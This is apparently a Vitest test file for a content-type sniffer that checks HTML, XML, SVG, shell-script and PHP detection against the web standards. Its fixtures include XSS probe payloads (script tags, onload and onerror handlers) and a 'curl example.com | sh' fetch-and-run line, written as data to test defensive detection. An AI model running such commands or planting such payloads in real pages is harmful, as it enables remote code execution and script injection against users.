import { describe, expect, it } from "vitest";
import { bytes } from "../testing/file-samples.ts";
import { sniff } from "./sniff.ts";
import { sniffText } from "./sniff-text.ts";

const typeOf = (text: string) => sniff(bytes(text))?.type ?? null;

/**
 * Representative rows of WHATWG MIME Sniffing §7.1 (Living Standard, 19 October 2026) that compute text/html: a
 * doctype, elements and a comment. Each matches in any case, before a tag-terminating byte: a space or ">".
 */
const ROWS = ["<!DOCTYPE HTML", "<HTML", "<SCRIPT", "<!--"];

describe("sniff: each text/html row of WHATWG MIME Sniffing §7.1", () => {
  it.for(ROWS)("%s before a space, and before >", (row) => {
    expect([typeOf(`${row} x`), typeOf(`${row}>x`)]).toEqual(["text/html", "text/html"]);
  });

  // The standard's whitespace bytes are the leading bytes every row ignores: HT, LF, FF, CR and SP. They are skipped
  // once, before any row is tried, so one element and one of the two rows that are not elements stand for all.
  it("reads a row after the standard's whitespace bytes", () => {
    expect([typeOf("\t\n\f\r <HTML>"), typeOf("\t\n\f\r <!--")]).toEqual(["text/html", "text/html"]);
  });

  // A doctype's name is its whole name; an element's is too, which "where a tag ends" holds with "<br2>".
  it("does not match <!DOCTYPE HTML inside a longer name", () => {
    expect(typeOf("<!DOCTYPE HTMLx><y>")).toBeNull();
  });

  it("reads the <?xml row as XML", () => {
    expect(typeOf("<?xml")).toBe("application/xml");
  });
});

describe("sniff: where a tag ends (M11-R131)", () => {
  it.for([
    // Review finding G6: a root's name ended anywhere, so notation and mail headers read as web pages.
    { name: "an inner product", input: "<a,b> denotes the inner product of a and b" },
    { name: "a tag name that goes on after a row's letters", input: "<br2>" },
    // Not a whitespace byte of the standard: a vertical tab is content.
    { name: "a tag after a vertical tab", input: "\x0b<html>" },
  ])("detects nothing in $name", ({ input }) => {
    expect(typeOf(input)).toBeNull();
  });

  it.for([
    // Chromium (kSniffableTags) and Firefox (network.mimesniff.non_standard_html_comment) take "<!--" before any byte.
    { name: "a comment that never ends", input: "<!--x" },
    // Wider than the standard on purpose (M10-K1): an HTML parser ends a tag's name at "/" too.
    { name: "a tag ended by a slash", input: "<br/>" },
    { name: "a row's tag as the root after a doctype of another name", input: "<!DOCTYPE x><script>alert(1)</script>" },
  ])("detects a web page in $name", ({ input }) => {
    expect(typeOf(input)).toBe("text/html");
  });
});

describe("sniff: scripts and HTML applications a signature at byte 0 missed (M11-R136)", () => {
  // execve(2) runs it not, but a shell that gets ENOEXEC runs the file as a shell script (POSIX.1-2024 §2.9.1.4).
  it("detects a script behind a UTF-8 byte order mark", () => {
    expect(typeOf("\xef\xbb\xbf#!/bin/sh\ncurl example.com | sh\n")).toBe("text/x-shellscript");
  });

  it("detects a web page in an HTML application's own element after a comment", () => {
    expect(typeOf("<!--x--><hta:application>")).toBe("text/html");
  });

  it("detects nothing in a #! line further down", () => {
    expect(typeOf("notes\n#!/bin/sh\n")).toBeNull();
  });
});

describe("sniff: text built to make a pattern slow (M11-R211)", () => {
  // The doctype pattern tried every split of a run of blanks between two of its parts: 6.8 ms for the 4 KiB the plugin
  // reads and 1.4 s for the 64,000 characters here, where a linear read takes about 1 ms (measured 2026-11-21).
  it("reads a doctype whose subset is never followed by its end in linear time", () => {
    const text = bytes(`<!doctype[${"] ".repeat(32_000)}`);
    const started = performance.now();
    sniffText(text);
    expect(performance.now() - started).toBeLessThan(250);
  });
});

// XML 1.0 §2.8, doctypedecl and intSubset: a ">" or "]>" inside a quoted literal (§2.3), a comment (§2.5) or a
// processing instruction (§2.6) is that part's text, and the doctype goes on after it.
describe("sniff: the root element behind a doctype an XML parser reads to its end (M11-R220)", () => {
  it.for([
    { name: "an entity value in double quotes", doctype: '<!DOCTYPE x [<!ENTITY a "]>">]>' },
    { name: "a comment in the subset", doctype: "<!DOCTYPE x [<!-- ]> -->]>" },
    { name: "a processing instruction in the subset", doctype: "<!DOCTYPE x [<?p ]> ?>]>" },
  ])("finds an SVG root after a ]> or > inside $name", ({ doctype }) => {
    const svg = "<svg onload=alert(1)>";
    expect([typeOf(doctype + svg), typeOf(`<?xml version="1.0"?>${doctype}${svg}`)]).toEqual([
      "image/svg+xml",
      "image/svg+xml",
    ]);
  });

  // HTML Standard §13.2.5, the DOCTYPE states: an HTML parser ends a doctype at its first ">", inside quotes and
  // brackets too, so a browser that gets these as a web page runs what follows it.
  it("finds a script behind the first > of a doctype with no XML declaration", () => {
    expect(typeOf('<!DOCTYPE x "><script>alert(1)</script>"><y>')).toBe("text/html");
  });

  it("reads a declared XML document's doctype as an XML parser only", () => {
    expect(typeOf('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "><p>b</p>">]><x>&a;</x>')).toBe("application/xml");
  });

  // The plugin reads 4 KiB: a document whose doctype is still open there shows no root, and is XML whatever follows.
  it("reads a doctype with a subset that fills the read as XML", () => {
    const input = `<!DOCTYPE x [${" ".repeat(4096)}]><svg>`;
    expect(typeOf(input.slice(0, 4096))).toBe("application/xml");
  });

  it("still reads an HTML doctype that does not end as a web page", () => {
    expect(typeOf('<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN')).toBe("text/html");
  });

  it("reads HTML5 doctypes with tabs, newlines, or extra spaces before or after html as text/html", () => {
    for (const sample of [
      "<!DOCTYPE html\n><img src=x onerror=alert(1)>",
      "<!DOCTYPE html\r\n><span><script>alert(1)</script></span>",
      "<!DOCTYPE\thtml><details open ontoggle=alert(1)>",
      "<!DOCTYPE  html><section><script>alert(1)</script></section>",
    ]) {
      expect(typeOf(sample)).toBe("text/html");
    }
  });
});

// One rule for a root the 4 KiB read does not reach (M11-R258): text that has shown a doctype is a document, and one
// whose prolog is still going where the read ends is XML, as with a doctype that is itself still open (M11-R220).
describe("sniff: a document whose root lies past the read (M11-R258)", () => {
  const svg = "<svg onload=alert(1)>";
  const blanks = " ".repeat(5000);

  it.for([
    { name: "blanks that outlast the read", input: `<!DOCTYPE svg>${blanks}${svg}` },
    // The read ends three characters into what comes next: where it falls decides nothing.
    { name: "a root whose name the read cuts", input: `<!DOCTYPE svg>${" ".repeat(4079)}${svg}` },
  ])("reads a doctype followed by $name as XML", ({ input }) => {
    expect(typeOf(input.slice(0, 4096))).toBe("application/xml");
  });

  // Text that opens with a processing instruction and shows no doctype is not known to be a document: PHP source
  // opens with "<?php" and, by PHP's own convention, never closes it.
  it("shows no type for PHP source with an opening processing instruction that outlasts the read", () => {
    const input = `<?php\n${"$total += $row->price;\n".repeat(200)}`;
    expect(typeOf(input.slice(0, 4096))).toBeNull();
  });
});

// HTML Standard §13.2.5.6 (tag open state) and §13.2.5.41 (bogus comment state): an HTML parser reads "<?" as the
// start of a comment that ends at the first ">", so a browser that gets the file as a web page runs what follows.
describe("sniff: a processing instruction as an HTML parser reads it (M11-R258)", () => {
  it("finds a script behind the first > of a processing instruction", () => {
    expect(typeOf("<?p a><script>alert(1)</script> ?><y>")).toBe("text/html");
  });

  // The comment an HTML parser makes of it ends at the comparison; code follows, and the tag further on is no root.
  it("shows no type for PHP source that compares with > and prints a tag further on", () => {
    expect(typeOf('<?php if ($a > 0) { echo "<b>x</b>"; }')).toBeNull();
  });
});
